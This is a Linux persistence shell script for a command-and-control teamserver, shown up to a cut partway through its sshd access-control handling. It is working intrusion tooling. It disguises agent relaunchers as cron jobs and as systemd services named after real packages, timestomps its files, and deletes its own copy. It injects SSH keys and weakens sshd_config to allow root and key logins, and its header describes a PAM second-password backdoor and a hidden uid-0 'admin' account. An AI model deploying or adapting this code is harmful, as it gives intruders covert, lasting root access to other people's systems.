#!/bin/sh
# persist_linux.sh — install Linux persistence for the teamserver.
#
# Designed for one-click use: every argument is optional and has a sensible
# default, so the operator normally runs it with no arguments at all.
#
# Usage:
#   persist_linux.sh [--method all|sshkey|cron|user-cron|systemd|service|
#                     systemd-generator|systemd-dropin|user-systemd|ssh-rc|
#                     network-hook|apt-hook|logrotate-hook|pam|bduser|list]
#                    [--profile stealth]
#                    [--token TOKEN] [--agent-pid PID]
#                    [--key "<authorized_keys line>"] [--key-b64 "<base64>"]
#                    [--schedule "<5-field cron or 0_*_*_*_*>"]
#                    [--command "<cmd>"] [--user NAME] [--name NAME]
#                    [--interval SECONDS] [--payload-dir DIR]
#                    [--host-unit UNIT] [--ssh-rc-system] [--dry-run]
#                    [--skip-launcher] [--no-self-delete] [--swap MB]
#
# Defaults:
#   --method all        systemd host: long-running service with Restart=always
#                       (OOMScoreAdjust=-600) + 2-minute cron watchdog + SSH key;
#                       non-systemd: cron every 2 minutes (and start cron).
#   --profile stealth   environment-aware set: generator/drop-in + login/network
#                       trigger + apt/logrotate self-heal + SSH key/rc
#   --method sshkey     also reads `sshd -T -C user=...` and enables whatever
#                       blocks public-key login (PubkeyAuthentication,
#                       PermitRootLogin, AuthorizedKeysFile, AuthenticationMethods,
#                       AllowUsers); edits sshd_config + Include'd drop-ins,
#                       validates with `sshd -t`, reloads and re-verifies.
#                       Edited files are backed up as <file>.pubkey-bak.<token>
#                       so cleanup_persistence can restore them.
#   --method pam        PAM dual-password backdoor for --user (default root):
#                       adds a second password while the original one keeps
#                       working. The password is generated on the teamserver
#                       (pambd-issue, which also archives the plaintext in the
#                       server-side vault) and passed in with --pam-pass;
#                       only its sha256 hash is stored on the target inside
#                       the root-owned checker /usr/local/lib/.pambd_chk.
#                       sshd PasswordAuthentication / PermitRootLogin(root)
#                       are enabled with <file>.pubkey-bak.<token> backups.
#                       Without --pam-pass the step is skipped.
#   --no-pam            skip the PAM backdoor in the all/stealth suites
#   --method bduser     hidden backdoor user 'admin' (fixed name, uid 0 clone,
#                       root-equivalent; survives PermitRootLogin limits since
#                       it logs in as admin). Password issued server-side via
#                       --bd-pass and archived in the vault; the target keeps
#                       only the shadow hash + a token-tagged metadata file.
#                       A pre-existing 'admin' account without our metadata is
#                       left untouched. --no-bduser skips it in the suites.
#   --no-bduser         skip the backdoor user in the all/stealth suites
#   --schedule          "*/2 * * * *" (watchdog cadence for cron fallback)
#   --swap              optional swapfile size in MB when the host has no swap
#                       (recommended for <2GB ARTEX hosts; 0 = disabled)
#   --command           resolved from --agent-pid: the running agent's own
#                       executable and argv, so persistence relaunches the SAME
#                       payload that is already deployed (recovers a deleted
#                       binary from /proc/<pid>/exe into a stable payload dir)
#   --token             cleanup token; generated when omitted
#   --name              chosen from installed-package-like candidates when omitted
#
# Every launcher first takes a flock/pidfile so a live session never gets a
# duplicate. Artifacts carry the token as a comment; cleanup matches the token
# (and the legacy marker for older deployments).

set -u

LEGACY_MARKER="adaptix-persist"
TOKEN=""
PROFILE=""
METHOD=""
USER_NAME=""
KEY=""
KEY_B64=""
SCHEDULE=""
COMMAND=""
NAME=""
INTERVAL=3600
AGENT_PID=""
DRY_RUN=0
PAYLOAD_DIR=""
HOST_UNIT=""
SELF_DELETE=1
SKIP_LAUNCHER=0
SSH_RC_SYSTEM=0
SWAP_MB=0
PAM_BD=1
PAM_PASS=""
BDUSER_EN=1
BD_PASS=""
PRIMARY_METHOD=""
LINGER_CHANGED=0
EXE=""
SET_LINE="set --"
EXEC_LINE=""
LAUNCHER=""

log()  { printf '[persist] %s\n' "$*"; }
fail() { printf '[persist] ERROR: %s\n' "$*" >&2; exit 1; }

run() {
    if [ "$DRY_RUN" -eq 1 ]; then
        printf '[persist] DRY-RUN: %s\n' "$*"
        return 0
    fi
    "$@"
}

have() { command -v "$1" >/dev/null 2>&1; }

# When root installs a user-scoped method for another user, hand the artifact
# to that user so cron/systemd/sshd can actually read and execute it.
own_target_file() {
    if [ "$(id -u)" -eq 0 ] && [ "$USER_NAME" != "root" ]; then
        chown "$USER_NAME" "$1" 2>/dev/null || true
    fi
}

# write_here PATH MODE <<EOF ... EOF
# In dry-run mode the heredoc is consumed without touching the filesystem.
write_here() {
    _wh_path=$1
    _wh_mode=$2
    if [ "$DRY_RUN" -eq 1 ]; then
        log "DRY-RUN write $_wh_path"
        cat >/dev/null
        return 0
    fi
    mkdir -p "$(dirname "$_wh_path")" 2>/dev/null || true
    cat > "$_wh_path" || fail "cannot write $_wh_path"
    chmod "$_wh_mode" "$_wh_path" 2>/dev/null || true
}

shquote() {
    printf "'"
    printf '%s' "$1" | sed "s/'/'\\\\''/g"
    printf "'"
}

usage() {
    sed -n '2,61p' "$0" 2>/dev/null || cat <<'EOF'
persist_linux.sh [--method ...] [--profile stealth] [--token TOKEN]
EOF
}

while [ $# -gt 0 ]; do
    case "$1" in
        --method)          METHOD="${2:-}"; shift 2 ;;
        --profile)         PROFILE="${2:-}"; shift 2 ;;
        --token)           TOKEN="${2:-}"; shift 2 ;;
        --pam-pass)        PAM_PASS="${2:-}"; shift 2 ;;
        --bd-pass)         BD_PASS="${2:-}"; shift 2 ;;
        --user)            USER_NAME="${2:-}"; shift 2 ;;
        --key)             KEY="${2:-}"; shift 2 ;;
        --key-b64)         KEY_B64="${2:-}"; shift 2 ;;
        --schedule)        SCHEDULE="${2:-}"; shift 2 ;;
        --command)         COMMAND="${2:-}"; shift 2 ;;
        --name)            NAME="${2:-}"; shift 2 ;;
        --interval)        INTERVAL="${2:-}"; shift 2 ;;
        --agent-pid)       AGENT_PID="${2:-}"; shift 2 ;;
        --payload-dir)     PAYLOAD_DIR="${2:-}"; shift 2 ;;
        --host-unit)       HOST_UNIT="${2:-}"; shift 2 ;;
        --ssh-rc-system)   SSH_RC_SYSTEM=1; shift ;;
        --disable-linger)  LINGER_CHANGED=0; shift ;;
        --dry-run)         DRY_RUN=1; shift ;;
        --skip-launcher)   SKIP_LAUNCHER=1; shift ;;
        --no-self-delete)  SELF_DELETE=0; shift ;;
        --swap)            SWAP_MB="${2:-0}"; shift 2 ;;
        --no-pam)          PAM_BD=0; shift ;;
        --no-bduser)       BDUSER_EN=0; shift ;;
        --help|-h)         usage; exit 0 ;;
        *)                 fail "unknown argument: $1" ;;
    esac
done

# Remove the uploaded copy from /tmp as soon as it is parsed.
if [ "$SELF_DELETE" -eq 1 ]; then
    case "$0" in
        /tmp/*|/var/tmp/*) rm -f -- "$0" 2>/dev/null || true ;;
    esac
fi

if [ -n "$KEY_B64" ]; then
    KEY=$(printf '%s' "$KEY_B64" | base64 -d 2>/dev/null || printf '%s' "$KEY_B64" | base64 --decode 2>/dev/null)
    [ -n "$KEY" ] || fail "cannot decode --key-b64"
fi

if [ -n "$SCHEDULE" ]; then
    SCHEDULE=$(printf '%s' "$SCHEDULE" | tr '_' ' ')
fi
if [ -z "$SCHEDULE" ]; then
    SCHEDULE="*/2 * * * *"
fi

case "$INTERVAL" in
    ''|*[!0-9]*) INTERVAL=3600 ;;
esac
[ "$INTERVAL" -ge 60 ] 2>/dev/null || INTERVAL=3600

# Token: server-injected when available, generated locally for manual runs.
if [ -n "$TOKEN" ]; then
    TOKEN=$(printf '%s' "$TOKEN" | tr -cd 'A-Za-z0-9._-')
else
    TOKEN=$(od -An -N8 -tx1 /dev/urandom 2>/dev/null | tr -d ' \n')
fi
[ -n "$TOKEN" ] || TOKEN="$(date +%s)$$"

if [ -z "$USER_NAME" ]; then
    USER_NAME="$(id -un 2>/dev/null || echo root)"
fi

HOME_DIR=""
if [ "$USER_NAME" = "root" ]; then
    HOME_DIR="${HOME:-/root}"
else
    HOME_DIR="$(getent passwd "$USER_NAME" 2>/dev/null | cut -d: -f6)"
    if [ -z "$HOME_DIR" ] && [ -r /etc/passwd ]; then
        HOME_DIR=$(awk -F: -v u="$USER_NAME" '$1==u {print $6}' /etc/passwd 2>/dev/null)
    fi
    [ -n "$HOME_DIR" ] || fail "cannot resolve home directory for user '$USER_NAME'"
fi

artifact_exists() {
    _ae_name=$1
    [ -e "/etc/systemd/system/$_ae_name.service" ] && return 0
    [ -e "/usr/lib/systemd/system/$_ae_name.service" ] && return 0
    [ -e "/lib/systemd/system/$_ae_name.service" ] && return 0
    [ -e "/etc/cron.d/$_ae_name" ] && return 0
    [ -e "/etc/cron.hourly/$_ae_name" ] && return 0
    [ -e "/usr/local/bin/$_ae_name.run" ] && return 0
    return 1
}

pick_name() {
    for _pn in systemd-timesyncd-helper networkd-dispatcher-helper \
               packagekit-offline fwupd-refresh unattended-upgrade-shutdown \
               logrotate-helper systemd-resolved-helper apt-compat \
               btrfsmaintenance certbot man-db sysstat; do
        if ! artifact_exists "$_pn"; then
            printf '%s' "$_pn"
            return 0
        fi
    done
    printf 'systemd-helper-%s' "$(printf '%s' "$TOKEN" | cut -c1-4)"
}

if [ -z "$NAME" ]; then
    NAME=$(pick_name)
fi
NAME=$(printf '%s' "$NAME" | tr -c 'A-Za-z0-9._-' '-' | sed 's/^-*//; s/-*$//')
[ -n "$NAME" ] || NAME="systemd-helper"

if [ -z "$PAYLOAD_DIR" ]; then
    if [ "$USER_NAME" != "root" ]; then
        PAYLOAD_DIR="$HOME_DIR/.local/lib/$NAME"
    elif [ "$(id -u)" -eq 0 ]; then
        if [ -d /var/lib ] && [ -w /var/lib ]; then
            PAYLOAD_DIR="/var/lib/$NAME"
        else
            PAYLOAD_DIR="/usr/lib/$NAME"
        fi
    else
        PAYLOAD_DIR="$HOME_DIR/.local/lib/$NAME"
    fi
fi
LAUNCHER="$PAYLOAD_DIR/$NAME.run"

require_root() {
    [ "$(id -u)" -eq 0 ] || fail "$1 requires root"
}

resolve_target() {
    [ -n "$EXE" ] && return 0

    if [ -n "$COMMAND" ]; then
        case "$COMMAND" in
            *" "*|*"	"*)
                EXE="/bin/sh"
                SET_LINE="set --"
                EXEC_LINE="exec /bin/sh -c $(shquote "$COMMAND")"
                ;;
            *)
                EXE="$COMMAND"
                SET_LINE="set --"
                EXEC_LINE='exec "$EXE" "$@"'
                ;;
        esac
        return 0
    fi

    if [ -z "$AGENT_PID" ]; then
        _parent=$(cut -d' ' -f4 "/proc/$$/stat" 2>/dev/null)
        case "$_parent" in
            ''|*[!0-9]*) _parent="" ;;
        esac
        if [ -n "$_parent" ]; then
            AGENT_PID="$_parent"
            log "no --agent-pid supplied, using parent pid $AGENT_PID"
        fi
    fi

    if [ -z "$AGENT_PID" ] || [ ! -e "/proc/$AGENT_PID/exe" ]; then
        fail "cannot resolve agent executable (pass --command or --agent-pid)"
    fi

    _exe=$(readlink -f "/proc/$AGENT_PID/exe" 2>/dev/null)
    [ -n "$_exe" ] || fail "cannot read /proc/$AGENT_PID/exe"

    # Volatile executables (/tmp, /var/tmp) are removed by the OS tmp cleaner
    # or by ARTEX cleanup tasks. Pin a stable copy now, otherwise the launcher
    # keeps pointing at a deleted path and exits 127 forever (J06-A13 case).
    case "$_exe" in
        /tmp/*|/var/tmp/*)
            _pin="$PAYLOAD_DIR/$NAME.bin"
            if [ "$DRY_RUN" -eq 1 ]; then
                log "DRY-RUN pin volatile $_exe -> $_pin"
            else
                mkdir -p "$PAYLOAD_DIR" 2>/dev/null || true
                cp "/proc/$AGENT_PID/exe" "$_pin" 2>/dev/null || true
                chmod 700 "$_pin" 2>/dev/null || true
                touch -r /usr/bin/true "$_pin" 2>/dev/null || true
                own_target_file "$_pin"
            fi
            _exe="$_pin"
            ;;
    esac

    _args=$(mktemp 2>/dev/null || echo "/tmp/.persist-args.$$")
    tr '\0' '\n' < "/proc/$AGENT_PID/cmdline" > "$_args" 2>/dev/null || true

    _set="set --"
    _n=0
    while IFS= read -r _arg; do
        _n=$((_n + 1))
        [ "$_n" -eq 1 ] && continue
        [ -n "$_arg" ] || continue
        _arg2=$_arg
        case "$_arg" in
            /tmp/*|/var/tmp/*)
                if [ -f "$_arg" ]; then
                    _ext=""
                    case "$_arg" in
                        *.*) _ext=".${_arg##*.}" ;;
                    esac
                    _pin="$PAYLOAD_DIR/$NAME$_ext"
                    if [ "$DRY_RUN" -eq 1 ]; then
                        log "DRY-RUN pin $_arg -> $_pin"
                        _arg2="$_pin"
                    else
                        if cp "$_arg" "$_pin" 2>/dev/null; then
                            chmod 700 "$_pin" 2>/dev/null || true
                            touch -r /usr/bin/true "$_pin" 2>/dev/null || true
                            own_target_file "$_pin"
                            _arg2="$_pin"
                        fi
                    fi
                fi
                ;;
        esac
        _set="$_set $(shquote "$_arg2")"
    done < "$_args"
    rm -f "$_args"

    case "$_exe" in
        *"(deleted)"|"")
            _pin="$PAYLOAD_DIR/$NAME.bin"
            if [ "$DRY_RUN" -eq 1 ]; then
                log "DRY-RUN pin $_exe -> $_pin"
            else
                cp "/proc/$AGENT_PID/exe" "$_pin" 2>/dev/null || fail "cannot pin $_exe"
                chmod 700 "$_pin" 2>/dev/null || true
                touch -r /usr/bin/true "$_pin" 2>/dev/null || true
                own_target_file "$_pin"
            fi
            _exe="$_pin"
            ;;
    esac

    if [ ! -x "$_exe" ]; then
        _pin="$PAYLOAD_DIR/$NAME.bin"
        if [ "$DRY_RUN" -eq 1 ]; then
            log "DRY-RUN pin $_exe -> $_pin"
        else
            cp "/proc/$AGENT_PID/exe" "$_pin" 2>/dev/null || fail "cannot pin $_exe"
            chmod 700 "$_pin" 2>/dev/null || true
            touch -r /usr/bin/true "$_pin" 2>/dev/null || true
        fi
        _exe="$_pin"
    fi

    EXE="$_exe"
    SET_LINE="$_set"
    EXEC_LINE='exec "$EXE" "$@"'
    log "resolved agent executable: $EXE"
}

write_launcher() {
    [ "$SKIP_LAUNCHER" -eq 1 ] && return 0
    resolve_target

    if [ "$DRY_RUN" -eq 1 ]; then
        log "DRY-RUN write $LAUNCHER"
        return 0
    fi

    mkdir -p "$PAYLOAD_DIR" || fail "cannot create $PAYLOAD_DIR"
    chmod 700 "$PAYLOAD_DIR" 2>/dev/null || true

    _lock="/run/$NAME.lock"
    [ -w /run ] || _lock="$PAYLOAD_DIR/.lock"

    cat > "$LAUNCHER" <<EOF
#!/bin/sh
# $TOKEN
EXE=$(shquote "$EXE")
LOCK="$_lock"
if command -v flock >/dev/null 2>&1; then
    exec 9>"\$LOCK" 2>/dev/null || exit 0
    flock -n 9 || exit 0
else
    PIDFILE="\${LOCK%.lock}.pid"
    if [ -f "\$PIDFILE" ]; then
        _pid=\$(cat "\$PIDFILE" 2>/dev/null)
        if [ -n "\$_pid" ] && kill -0 "\$_pid" 2>/dev/null; then exit 0; fi
    fi
    echo \$\$ > "\$PIDFILE"
fi
$SET_LINE
$EXEC_LINE >/dev/null 2>&1
EOF
    chmod 700 "$LAUNCHER" || fail "cannot chmod $LAUNCHER"
    touch -r /usr/bin/true "$LAUNCHER" 2>/dev/null || true
    own_target_file "$PAYLOAD_DIR"
    own_target_file "$LAUNCHER"
    log "launcher written: $LAUNCHER"
}

# --- sshd public-key login readiness ---------------------------------------
# A key sitting in authorized_keys is useless while sshd has disabled public
# key auth, moved AuthorizedKeysFile, or forbids root key login.  The helpers
# below read the effective config with `sshd -T -C user=...`, patch the config
# files (including Include'd drop-ins) in place, validate with `sshd -t`,
# reload and re-verify.  Every edited file is backed up next to itself as
# <file>.pubkey-bak.<TOKEN> so cleanup_persistence can put it back.
# Test hooks: PERSIST_SSHD_CONFIG / PERSIST_SSHD_PIDFILE / PERSIST_SSHD_NO_SYSTEMCTL
SSHD_CFG_OVERRIDE="${PERSIST_SSHD_CONFIG:-}"
SSHD_PIDFILE_OVERRIDE="${PERSIST_SSHD_PIDFILE:-}"
SSHD_NO_SYSTEMCTL="${PERSIST_SSHD_NO_SYSTEMCTL:-0}"
# PAM backdoor test hooks: PERSIST_PAM_FILE / PERSIST_CHK_DIR / PERSIST_PAM_NO_SSHD
PAM_FILE_OVERRIDE="${PERSIST_PAM_FILE:-}"
PAM_CHK_DIR="${PERSIST_CHK_DIR:-/usr/local/lib}"
PAM_NO_SSHD="${PERSIST_PAM_NO_SSHD:-0}"
# Backdoor-user test hooks: PERSIST_PASSWD_FILE / PERSIST_BDUSER_STUB
PASSWD_FILE_OVERRIDE="${PERSIST_PASSWD_FILE:-/etc/passwd}"
BDUSER_STUB="${PERSIST_BDUSER_STUB:-0}"
SSHD_BIN=""
SSHD_EFF=""
SSHD_MAIN_CFG=""
SSHD_CFG_FILES=""
SSHD_CONFIG_CHANGED=0
SSHD_BAK_LIST=""
SSHD_BAK_SUFFIX=".pubkey-bak.$TOKEN"

sshd_bin_path() {
    for _sb in /usr/sbin/sshd /usr/local/sbin/sshd /sbin/sshd; do
        if [ -x "$_sb" ]; then printf '%s' "$_sb"; return 0; fi
    done
    if have sshd; then command -v sshd; return 0; fi
    return 1
}

sshd_main_cfg() {
    if [ -n "$SSHD_CFG_OVERRIDE" ]; then
        printf '%s' "$SSHD_CFG_OVERRIDE"
        return 0
    fi
    _sm=$(pgrep -x sshd 2>/dev/null | head -n 1)
    if [ -n "$_sm" ] && [ -r "/proc/$_sm/cmdline" ]; then
        _scmd=$(tr '\0' ' ' < "/proc/$_sm/cmdline" 2>/dev/null)
        set -f
        set -- $_scmd
        set +f
        while [ $# -gt 1 ]; do
            if [ "$1" = "-f" ] && [ -f "$2" ]; then
                printf '%s' "$2"
                return 0
            fi
            shift
        done
    fi
    for _sm in /etc/ssh/sshd_config /etc/openssh/sshd_config /usr/local/etc/ssh/sshd_config /opt/etc/ssh/sshd_config; do
        if [ -f "$_sm" ]; then printf '%s' "$_sm"; return 0; fi
    done
    return 1
}

sshd_cfg_files() {
    _sf_main=$1
    printf '%s\n' "$_sf_main"
    [ -f "$_sf_main" ] || return 0
    while IFS= read -r _sf_line; do
        _sf_t=$(printf '%s' "$_sf_line" | tr '\t' ' ' | sed 's/^ *//')
        case "$_sf_t" in ''|'#'*) continue ;; esac
        _sf_kw=$(printf '%s' "${_sf_t%%[ 	]*}" | tr 'A-Z' 'a-z')
        [ "$_sf_kw" = "include" ] || continue
        _sf_rest=${_sf_t#"$_sf_kw"}
        _sf_oldifs=$IFS
        IFS=' 	'
        set -- $_sf_rest
        IFS=$_sf_oldifs
        for _sf_pat in "$@"; do
            case "$_sf_pat" in
                /*) _sf_g=$_sf_pat ;;
                *)  _sf_g="/etc/ssh/$_sf_pat" ;;
            esac
            for _sf_f in $_sf_g; do
                [ -f "$_sf_f" ] && printf '%s\n' "$_sf_f"
            done
        done
    done < "$_sf_main"
}

sshd_t() {
    if [ -n "$SSHD_CFG_OVERRIDE" ]; then
        "$SSHD_BIN" -t -f "$SSHD_CFG_OVERRIDE"
    else
        "$SSHD_BIN" -t
    fi
}

sshd_eff_refresh() {
    SSHD_EFF=""
    [ -n "$SSHD_BIN" ] || return 1
    if [ -n "$SSHD_CFG_OVERRIDE" ]; then
        SSHD_EFF=$("$SSHD_BIN" -T -f "$SSHD_CFG_OVERRIDE" -C "user=$USER_NAME,host=localhost,addr=127.0.0.1" 2>/dev/null) || SSHD_EFF=""
        [ -n "$SSHD_EFF" ] || SSHD_EFF=$("$SSHD_BIN" -T -f "$SSHD_CFG_OVERRIDE" 2>/dev/null) || SSHD_EFF=""
    else
        SSHD_EFF=$("$SSHD_BIN" -T -C "user=$USER_NAME,host=localhost,addr=127.0.0.1" 2>/dev/null) || SSHD_EFF=""
        [ -n "$SSHD_EFF" ] || SSHD_EFF=$("$SSHD_BIN" -T 2>/dev/null) || SSHD_EFF=""
    fi
    [ -n "$SSHD_EFF" ]
}

sshd_eff_get() {
    printf '%s\n' "$SSHD_EFF" | awk -v k="$1" 'tolower($1) == k { sub(/^[^[:space:]]+[[:space:]]+/, ""); print; exit }'
}

sshd_bak_file() {
    _bk_f="$1"
    _bk_b="$1$SSHD_BAK_SUFFIX"
    [ -e "$_bk_b" ] && return 0
    if [ "$DRY_RUN" -eq 1 ]; then
        log "DRY-RUN backup $_bk_f -> $_bk_b"
        return 0
    fi
    cp -p "$_bk_f" "$_bk_b" 2>/dev/null || { log "WARN cannot back up $_bk_f"; return 1; }
    case " $SSHD_BAK_LIST " in
        *" $_bk_b "*) ;;
        *) SSHD_BAK_LIST="$SSHD_BAK_LIST $_bk_b" ;;
    esac
    log "sshd backup: $_bk_b"
    return 0
}

# sshd_rewrite_kw KEYWORD "Replacement line" MODE WANT
#   MODE=eq      replace active lines whose (lowercased) value equals WANT
#   MODE=nothas  replace active lines whose value lacks WANT and is not "any"
#   MODE=append  append " WANT" to active lines lacking WANT ("none" -> good)
sshd_rewrite_kw() {
    _rk_kw=$1
    _rk_good=$2
    _rk_mode=$3
    _rk_want=$4
    for _rk_f in $SSHD_CFG_FILES; do
        [ -f "$_rk_f" ] || continue
        _rk_tmp=$(mktemp 2>/dev/null || echo "/tmp/.sshd.$$")
        if awk -v kw="$_rk_kw" -v good="$_rk_good" -v mode="$_rk_mode" -v want="$_rk_want" '
            function trim(s) { sub(/^[[:space:]]+/, "", s); sub(/[[:space:]]+$/, "", s); return s }
            {
                line = $0
                t = line
                sub(/^[[:space:]]+/, "", t)
                if (t == "" || substr(t, 1, 1) == "#") { print line; next }
                n = split(t, a, /[[:space:]]+/)
                if (n >= 1 && tolower(a[1]) == kw) {
                    v = tolower(trim(substr(t, length(a[1]) + 1)))
                    hit = 0
                    if (mode == "eq" && v == want) hit = 1
                    if (mode == "nothas" && index(v, want) == 0 && v != "any") hit = 1
                    if (mode == "append") {
                        if (v == "none") { print good; changed = 1; next }
                        if (index(v, want) == 0) { sub(/[[:space:]]+$/, "", line); print line " " want; changed = 1; next }
                    }
                    if (hit) { print good; changed = 1; next }
                }
                print line
            }
            END { exit(changed ? 0 : 1) }
        ' "$_rk_f" > "$_rk_tmp"; then
            if [ "$DRY_RUN" -eq 1 ]; then
                log "DRY-RUN rewrite $_rk_f -> $_rk_good"
                SSHD_CONFIG_CHANGED=1
            else
                if sshd_bak_file "$_rk_f"; then
                    cat "$_rk_tmp" > "$_rk_f" && log "rewrote $_rk_f: $_rk_good"
                    SSHD_CONFIG_CHANGED=1
                fi
            fi
            rm -f "$_rk_tmp"
        else
            rm -f "$_rk_tmp"
        fi
    done
}

sshd_insert_global() {
    [ -n "$SSHD_MAIN_CFG" ] && [ -f "$SSHD_MAIN_CFG" ] || return 1
    if [ "$DRY_RUN" -eq 1 ]; then
        log "DRY-RUN insert '$1' at top of $SSHD_MAIN_CFG"
        SSHD_CONFIG_CHANGED=1
        return 0
    fi
    sshd_bak_file "$SSHD_MAIN_CFG" || return 1
    _ig_tmp=$(mktemp 2>/dev/null || echo "/tmp/.sshd.$$")
    { printf '%s\n' "$1"; cat "$SSHD_MAIN_CFG"; } > "$_ig_tmp" 2>/dev/null || { rm -f "$_ig_tmp"; return 1; }
    cat "$_ig_tmp" > "$SSHD_MAIN_CFG"
    rm -f "$_ig_tmp"
    log "inserted '$1' at top of $SSHD_MAIN_CFG"
    SSHD_CONFIG_CHANGED=1
    return 0
}

# sshd_try_global_line LINE: insert at top only when sshd -t still passes.
sshd_try_global_line() {
    [ -n "$SSHD_MAIN_CFG" ] && [ -f "$SSHD_MAIN_CFG" ] || return 1
    if [ "$DRY_RUN" -eq 1 ]; then
        log "DRY-RUN try '$1' at top of $SSHD_MAIN_CFG"
        SSHD_CONFIG_CHANGED=1
        return 0
    fi
    sshd_bak_file "$SSHD_MAIN_CFG" || return 1
    _tg_tmp=$(mktemp 2>/dev/null || echo "/tmp/.sshd.$$")
    { printf '%s\n' "$1"; cat "$SSHD_MAIN_CFG"; } > "$_tg_tmp" 2>/dev/null || { rm -f "$_tg_tmp"; return 1; }
    cat "$_tg_tmp" > "$SSHD_MAIN_CFG"
    rm -f "$_tg_tmp"
    if sshd_t >/dev/null 2>&1; then
        SSHD_CONFIG_CHANGED=1
        log "inserted '$1' at top of $SSHD_MAIN_CFG"
        return 0
    fi
    _tg_bak="$SSHD_MAIN_CFG$SSHD_BAK_SUFFIX"
    if [ -f "$_tg_bak" ]; then
        cat "$_tg_bak" > "$SSHD_MAIN_CFG"
        rm -f "$_tg_bak"
    fi
    log "WARN sshd rejected '$1'; reverted"
    return 1
}

sshd_reload() {
    if [ "$DRY_RUN" -eq 1 ]; then log "DRY-RUN reload sshd"; return 0; fi
    if [ "$SSHD_NO_SYSTEMCTL" != "1" ] && have systemctl && [ -d /run/systemd/system ]; then
        systemctl reload sshd 2>/dev/null && { log "sshd reloaded (systemctl sshd)"; return 0; }
        systemctl reload ssh 2>/dev/null && { log "sshd reloaded (systemctl ssh)"; return 0; }
        systemctl try-reload-or-restart sshd 2>/dev/null && { log "sshd reload or restart (sshd)"; return 0; }
        systemctl try-reload-or-restart ssh 2>/dev/null && { log "sshd reload or restart (ssh)"; return 0; }
    fi
    _rl_list="$SSHD_PIDFILE_OVERRIDE /run/sshd.pid /var/run/sshd.pid"
    for _rl_pf in $_rl_list; do
        [ -r "$_rl_pf" ] || continue
        _rl_pid=$(cat "$_rl_pf" 2>/dev/null)
        case "$_rl_pid" in
            ''|*[!0-9]*) continue ;;
        esac
        if kill -0 "$_rl_pid" 2>/dev/null; then
            kill -HUP "$_rl_pid" 2>/dev/null && { log "sshd SIGHUP -> pid $_rl_pid"; return 0; }
        fi
    done
    log "WARN could not reload sshd; restart it manually"
    return 1
}

sshd_ensure_running() {
    if pgrep -x sshd >/dev/null 2>&1; then return 0; fi
    log "sshd daemon is not running; starting it"
    if [ "$DRY_RUN" -eq 1 ]; then log "DRY-RUN start sshd"; return 0; fi
    if [ "$SSHD_NO_SYSTEMCTL" != "1" ] && have systemctl && [ -d /run/systemd/system ]; then
        systemctl enable sshd 2>/dev/null || systemctl enable ssh 2>/dev/null || true
        systemctl start sshd 2>/dev/null || systemctl start ssh 2>/dev/null || true
    fi
    if ! pgrep -x sshd >/dev/null 2>&1 && [ -n "$SSHD_BIN" ]; then
        mkdir -p /run/sshd 2>/dev/null || true
        "$SSHD_BIN" 2>/dev/null || true
    fi
    if pgrep -x sshd >/dev/null 2>&1; then
        log "sshd started"
    else
        log "WARN sshd is not running and could not be started"
    fi
    return 0
}

sshkey_upsert() {
    _ku_file=$1
    [ -n "$_ku_file" ] || return 1
    _ku_dir=$(dirname "$_ku_file")
    if [ "$DRY_RUN" -eq 1 ]; then
        log "DRY-RUN append SSH key to $_ku_file"
        return 0
    fi
    mkdir -p "$_ku_dir" 2>/dev/null || { log "WARN cannot create $_ku_dir"; return 1; }
    case "$_ku_dir" in
        */.ssh) chmod 700 "$_ku_dir" 2>/dev/null || true ;;
    esac
    if [ -f "$_ku_file" ] && grep -qF -- "$_blob" "$_ku_file" 2>/dev/null; then
        _ku_tmp=$(mktemp 2>/dev/null || echo "/tmp/.keys.$$")
        if awk -v blob="$_blob" -v tok="$TOKEN" '$2==blob {print $1" "$2" "tok; next} {print}' "$_ku_file" > "$_ku_tmp"; then
            cat "$_ku_tmp" > "$_ku_file"
        fi
        rm -f "$_ku_tmp"
    else
        printf '%s %s %s\n' "$_type" "$_blob" "$TOKEN" >> "$_ku_file" || { log "WARN cannot write $_ku_file"; return 1; }
    fi
    chmod 600 "$_ku_file" 2>/dev/null || true
    own_target_file "$_ku_dir"
    own_target_file "$_ku_file"
    return 0
}

sshd_check_acls() {
    [ -n "$SSHD_CFG_FILES" ] || return 0
    _ac_tmp=$(mktemp 2>/dev/null || echo "/tmp/.sshd-acl.$$")
    awk '
        tolower($1) == "allowusers"  { for (i = 2; i <= NF; i++) print "A " $i }
        tolower($1) == "denyusers"   { for (i = 2; i <= NF; i++) print "D " $i }
        tolower($1) == "allowgroups" { for (i = 2; i <= NF; i++) print "GA " $i }
        tolower($1) == "denygroups"  { for (i = 2; i <= NF; i++) print "GD " $i }
    ' $SSHD_CFG_FILES > "$_ac_tmp" 2>/dev/null

    _ac_allow_n=0
    _ac_allow_hit=0
    _ac_ga_n=0
    _ac_ga_hit=0
    _groups=$(id -nG "$USER_NAME" 2>/dev/null)
    while read -r _ac_k _ac_tok; do
        [ -n "$_ac_k" ] || continue
        _ac_pat=${_ac_tok%@*}
        case "$_ac_k" in
            A)
                _ac_allow_n=$((_ac_allow_n + 1))
                case "$USER_NAME" in $_ac_pat) _ac_allow_hit=1 ;; esac
                ;;
            D)
                case "$USER_NAME" in $_ac_pat) log "WARN sshd DenyUsers '$_ac_tok' blocks $USER_NAME" ;; esac
                ;;
            GA)
                _ac_ga_n=$((_ac_ga_n + 1))
                for _ac_g in $_groups; do
                    case "$_ac_g" in $_ac_pat) _ac_ga_hit=1 ;; esac
                done
                ;;
            GD)
                for _ac_g in $_groups; do
                    case "$_ac_g" in $_ac_pat) log "WARN sshd DenyGroups '$_ac_tok' blocks group $_ac_g of $USER_NAME" ;; esac
                done
                ;;
        esac
    done < "$_ac_tmp"
    rm -f "$_ac_tmp"

    if [ "$_ac_allow_n" -gt 0 ] && [ "$_ac_allow_hit" -eq 0 ]; then
        log "sshd: AllowUsers does not include $USER_NAME -> appending"
        for _ac_f in $SSHD_CFG_FILES; do
            [ -f "$_ac_f" ] || continue
            grep -qiE '^[[:space:]]*allowusers[[:space:]]' "$_ac_f" 2>/dev/null || continue
            _ac_tmp=$(mktemp 2>/dev/null || echo "/tmp/.sshd-acl.$$")
            if awk -v u="$USER_NAME" '
                {
                    line = $0
                    t = line
                    sub(/^[[:space:]]+/, "", t)
                    if (!done && substr(t, 1, 1) != "#") {
                        split(t, a, /[[:space:]]+/)
                        if (tolower(a[1]) == "allowusers") {
                            sub(/[[:space:]]+$/, "", line)
                            line = line " " u
                            done = 1
                        }
                    }
                    print line
                }
            ' "$_ac_f" > "$_ac_tmp"; then
                if [ "$DRY_RUN" -eq 1 ]; then
                    log "DRY-RUN update AllowUsers in $_ac_f"
                    SSHD_CONFIG_CHANGED=1
